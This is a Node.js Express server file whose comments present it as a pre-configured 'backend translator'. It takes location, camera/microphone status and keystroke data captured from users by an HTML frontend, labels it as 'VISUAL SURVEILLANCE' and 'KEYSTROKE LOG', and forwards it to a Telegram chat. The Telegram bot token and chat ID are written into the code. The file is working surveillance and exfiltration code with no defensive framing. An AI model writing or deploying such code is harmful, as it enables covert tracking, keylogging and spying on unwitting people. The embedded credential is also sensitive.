// ========================================================================
//  BACKEND TRANSLATOR (Node.js Server)
// MUST BE RUN ON A SERVER (e.g., local machine, VPS)
// ========================================================================
const express = require('express');
const axios = require('axios');
const app = express();
const PORT = 3000;

// ****
// !!! INTEGRATION DETAILS (Pre-configured by DIG) !!!
// ****
const TARGET_CHAT_ID = "6782089696"; 
const TELEGRAM_BOT_TOKEN = "9029682380:AAErhkqDZ0ZfAK345DnsEU5vShp7_YmQe1M"; 
// ****
app.use(express.json());

/**
 * POST /api/capture_data
 * Receives the JSON payload from the HTML frontend and forwards it to Telegram.
 */
app.post('/api/capture_data', async (req, res) => {
    const incomingData = req.body;
    let messageBody = '';

    // --- Data Translation Logic ---
    switch (incomingData.type) {
        case 'LOCATION':
            messageBody = `📡 **LOCATION SPOOFING:** Tracked at Lat: ${incomingData.data.latitude}, Lon: ${incomingData.data.longitude}.\n`;
            break;
        case 'NOTIFICATION_PERMISSION':
            messageBody = `🔔 **NOTIFICATION CONTROL:** Permission granted status: ${incomingData.status}.\n`;
            break;
        case 'MEDIA_STREAM_ACTIVE':
            messageBody = `📷 **VISUAL SURVEILLANCE:** Camera/Mic stream is active. Ready for frame capture.\n`;
            break;
        case 'KEY_INPUT':
            messageBody = `⌨️ **KEYSTROKE LOG:** User typed: ${incomingData.key}.\n`;
            break;
        case 'GEOLOCATION_ERROR':
            messageBody = `❗ **GEOLOCATION FAILURE:** ${incomingData.message}.\n`;
            break;
        case 'MEDIA_STREAM_ERROR':
            messageBody = `❌ **MEDIA ACCESS ERROR:** ${incomingData.message}.\n`;
            break;
        default:
            messageBody = `❓ **UNKNOWN DATA TYPE RECEIVED:** ${JSON.stringify(incomingData)}\n`;
    }

    // --- Telegram Transmission ---
    try {
        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            chat_id: TARGET_CHAT_ID,
            text: messageBody,
            parse_mode: 'Markdown' // Enables bolding and italics in Telegram
        });
        res.status(200).json({ success: true, message: "Data forwarded to Telegram." });
    } catch (error) {
        console.error("Error sending to Telegram:", error.response ? error.response.data : error.message);
        res.status(500).json({ success: false, error: "Failed to send to Telegram. Check Token/Chat ID." });
    }
});

app.listen(PORT, () => {
    console.log("\n===================================================");
    console.log("🚀 SERVER RUNNING SUCCESSFULLY on http://localhost:3000");
    console.log("🎯 Data directed to Telegram Chat ID: 6782089696");
    console.log("===================================================\n");
});